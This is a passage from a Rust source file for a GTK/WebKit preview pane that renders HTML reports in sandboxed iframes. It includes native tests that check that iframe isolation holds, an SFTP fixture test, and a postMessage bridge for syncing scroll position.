            import { Button, H1, Stack } from 'cursor/canvas';
            import { useEffect, useState } from 'react';
            export default function Counter() {
                const [value, setValue] = useState(0);
                useEffect(() => {
                    const onMessage = e => {
                        if (e.source === parent && e.data === 'click') document.querySelector('button').click();
                    };
                    window.addEventListener('message', onMessage);
                    return () => window.removeEventListener('message', onMessage);
                }, []);
                useEffect(() => {
                    let boundary = 'accessible';
                    try { parent.document.body.dataset.changed = 'yes'; } catch (_) { boundary = 'opaque'; }
                    parent.postMessage('canvas:' + value + ':' + boundary, '*');
                }, [value]);
                return <Stack><H1>Test Canvas</H1><Button onClick={() => setValue(value + 1)}>Increase</Button></Stack>;
            }
        "#;
        let html = canvas::document_with_assets(source, "counter.canvas.tsx", ASSET_BASE).unwrap();
        // Test-only outer listener records the controlled fixture's message.
        let html = html.replace("<body>", "<body><script>window.addEventListener('message', e=>{if(typeof e.data==='string' && e.data.startsWith('canvas:')) window.counter=e.data;});</script>");
        let engine = engine::Engine::new(
            &html,
            Resources::new(Scope::Remote(
                RemoteLocation::parse("sftp://invalid.example/source")
                    .unwrap()
                    .unwrap(),
            )),
        )
        .unwrap();
        let window = gtk::Window::builder()
            .default_width(640)
            .default_height(480)
            .child(engine.widget())
            .build();
        window.present();
        glib::MainContext::default().block_on(async {
            glib::future_with_timeout(Duration::from_secs(20), async {
                while engine.evaluate("window.counter || ''").await.unwrap() != "canvas:0:opaque" {
                    glib::timeout_future(Duration::from_millis(25)).await;
                }
                engine.evaluate("document.querySelector('iframe').contentWindow.postMessage('click', '*'); 0").await.unwrap();
                while engine.evaluate("window.counter || ''").await.unwrap() != "canvas:1:opaque" {
                    glib::timeout_future(Duration::from_millis(25)).await;
                }
            }).await.expect("Canvas button did not update inside native WebKit");
        });
        window.close();
    }

    #[test]
    #[ignore = "requires WebKitGTK, private loopback SFTP and an isolated native display"]
    fn native_sftp_webkit_reads_verified_html_and_relative_json() {
        gtk::init().unwrap();
        let uri = std::env::var("JWM_KNOWLEDGE_SFTP_FIXTURE").expect("private SFTP fixture");
        let root = RemoteLocation::parse(&uri).unwrap().unwrap();
        assert!(
            matches!(&root, RemoteLocation::Sftp { server, .. } if server.rsplit('@').next().is_some_and(|server| server.starts_with("127.0.0.1:")))
        );
        let app = gtk::Application::builder()
            .application_id("org.jwm.Files.InteractiveSftpAcceptance")
            .flags(gio::ApplicationFlags::NON_UNIQUE)
            .build();
        app.register(gio::Cancellable::NONE).unwrap();
        let window = gtk::ApplicationWindow::builder()
            .application(&app)
            .default_width(640)
            .default_height(480)
            .build();
        window.present();
        glib::MainContext::default().block_on(async {
            glib::future_with_timeout(Duration::from_secs(25), async {
                let cancel = gio::Cancellable::new();
                remote_ssh::list(&root.uri(), &window, &cancel).await.unwrap();
                let file = root.child(OsStr::new("interactive.html")).unwrap();
                let prepared = prepare(Source::from_remote(root, file).unwrap(), PreviewCancel::default()).await.unwrap();
                let engine = engine::Engine::new(prepared.html.as_deref().unwrap(), Resources::new(prepared.assets)).unwrap();
                window.set_child(Some(engine.widget()));
                while engine.evaluate("!!document.querySelector('iframe') && document.readyState === 'complete'").await.unwrap() != "true" {
                    glib::timeout_future(Duration::from_millis(25)).await;
                }
                engine.evaluate("window.addEventListener('message', e=>window.remoteResult=e.data); document.querySelector('iframe').contentWindow.postMessage('read','*'); 0").await.unwrap();
                loop {
                    let result = engine.evaluate("window.remoteResult || ''").await.unwrap();
                    if !result.is_empty() {
                        assert_eq!(result, "sftp:73");
                        break;
                    }
                    glib::timeout_future(Duration::from_millis(25)).await;
                }
            }).await.expect("remote HTML and JSON did not render inside WebKit");
        });
        window.close();
    }
}

impl Pane {
    pub(in crate::knowledge_ui) async fn comparison_scroll_fraction(&self) -> Option<f64> {
        if !self.page.is_mapped() {
            return None;
        }
        let engine = self.presentation.borrow().as_ref()?.0.evaluation_handle();
        glib::future_with_timeout(std::time::Duration::from_millis(500), engine.evaluate("(() => { const f=document.querySelector('iframe'); if(f){f.contentWindow.postMessage({tag:'jwm-comparison-scroll',action:'read'},'*'); return String(window.__jwmComparisonScroll || 0);} return String(window.scrollY/Math.max(1,document.documentElement.scrollHeight-window.innerHeight)); })()")).await.ok()?.ok()?.parse::<f64>().ok().map(|v| v.clamp(0.0,1.0))
    }
    pub(in crate::knowledge_ui) async fn comparison_scroll_to(&self, fraction: f64) {
        if !self.page.is_mapped() {
            return;
        }
        let engine = self
            .presentation
            .borrow()
            .as_ref()
            .map(|p| p.0.evaluation_handle());
        if let Some(engine) = engine {
            let script = format!(
                "(() => {{ const fraction={}; const f=document.querySelector('iframe'); if(f){{f.contentWindow.postMessage({{tag:'jwm-comparison-scroll',action:'write',fraction}},'*'); window.__jwmComparisonScroll=fraction;}}else{{window.scrollTo(0,fraction*Math.max(0,document.documentElement.scrollHeight-window.innerHeight));}} return 'ok'; }})()",
                fraction.clamp(0.0, 1.0)
            );
            let _ = glib::future_with_timeout(
                std::time::Duration::from_millis(500),
                engine.evaluate(&script),
            )
            .await;
        }
    }
}

// Opaque report frames expose only a normalized display position, never file or
// native capabilities. The outer receiver accepts messages from its own frame.
fn comparison_document(mut html: String) -> String {
    const INNER: &str = r#"<script>(()=>{const send=()=>parent.postMessage({tag:'jwm-comparison-scroll',fraction:window.scrollY/Math.max(1,document.documentElement.scrollHeight-innerHeight)},'*');addEventListener('scroll',send,{passive:true});addEventListener('message',e=>{if(e.source!==parent||e.data?.tag!=='jwm-comparison-scroll')return;if(e.data.action==='write'&&Number.isFinite(e.data.fraction))scrollTo(0,Math.max(0,Math.min(1,e.data.fraction))*Math.max(0,document.documentElement.scrollHeight-innerHeight));send();});})();</script>"#;
    if let Some(start) = html.find("srcdoc=\"").map(|start| start + 8)
        && let Some(end) = html[start..].find('"').map(|end| start + end)
    {
        html.insert_str(end, &glib::markup_escape_text(INNER));
        html.push_str(r#"<script>addEventListener('message',e=>{const f=document.querySelector('iframe');if(f&&e.source===f.contentWindow&&e.data?.tag==='jwm-comparison-scroll'&&Number.isFinite(e.data.fraction))window.__jwmComparisonScroll=Math.max(0,Math.min(1,e.data.fraction));});</script>"#);
    }
    html
}

#[cfg(test)]
mod comparison_tests {
    use super::*;
    #[test]
    #[ignore = "requires isolated GTK display and WebKitGTK 6"]
    fn native_opaque_report_scroll_bridge_preserves_sandbox() {
        gtk::init().unwrap();
        let root = RemoteLocation::parse("sftp://localhost/tmp/unused-comparison-assets")
            .unwrap()
            .unwrap();
        let html = comparison_document(report_document(
            "<div style='height:4000px'>long verified report</div>",
            ASSET_BASE,
        ));
        assert!(html.contains("sandbox=\"allow-scripts\""));
        assert!(!html.contains("allow-same-origin"));
        let engine = engine::Engine::new(&html, Resources::new(Scope::Remote(root))).unwrap();
        let window = gtk::Window::builder()
            .default_width(640)
            .default_height(400)
            .child(engine.widget())
            .build();
        window.present();
        glib::MainContext::default().block_on(async {
            glib::future_with_timeout(Duration::from_secs(12), async {
                loop {
                    if engine.evaluate("!!document.querySelector('iframe') && document.readyState==='complete'").await.unwrap()=="true" {break;}
                    glib::timeout_future(Duration::from_millis(20)).await;
                }
                // Do not assign the outer cache: only the opaque child's actual
                // scroll handler can report this position back to the parent.
                loop {
                    engine.evaluate("document.querySelector('iframe').contentWindow.postMessage({tag:'jwm-comparison-scroll',action:'write',fraction:0.6},'*'); 'ok'").await.unwrap();
                    glib::timeout_future(Duration::from_millis(50)).await;
                    let position=engine.evaluate("String(window.__jwmComparisonScroll || 0)").await.unwrap().parse::<f64>().unwrap();
                    if (position-0.6).abs()<0.02 {break;}
                }
                let observer=engine.evaluation_handle();
                drop(observer);
                assert_eq!(engine.evaluate("document.readyState").await.unwrap(),"complete");
            }).await.expect("opaque report did not report its real scroll position");
        });
        window.close();
    }
}

fn viewport_width(value: Option<&str>) -> &'static str {
    match value {
        Some("1440") => "1440px",
        Some("1024") => "1024px",
        Some("768") => "768px",
        _ => "none",
    }
}
fn viewport_document(mut html: String, value: Option<&str>) -> String {
    html.push_str(&format!("<style>:root{{--jwm-report-viewport:{}}}iframe{{max-width:var(--jwm-report-viewport);margin:0 auto}}</style>",viewport_width(value)));
    html
}
impl Pane {
    fn apply_viewport(self: &Rc<Self>) {
        if !self
            .source
            .borrow()
            .as_ref()
            .is_some_and(|s| s.format == DocumentFormat::Html)
        {
            return;
        }
        let engine = self
            .presentation
            .borrow()
            .as_ref()
            .map(|p| p.0.evaluation_handle());
        let Some(engine) = engine else {
            return;
        };
        let width = viewport_width(self.viewport.active_id().as_deref());
        glib::spawn_future_local(async move {
            let script = format!(
                "document.documentElement.style.setProperty('--jwm-report-viewport','{width}'); 'ok'"
            );
            let _ = glib::future_with_timeout(Duration::from_millis(500), engine.evaluate(&script))
                .await;
        });
    }
}

#[cfg(test)]
mod viewport_tests;

#[cfg(test)]
mod wheel_tests;
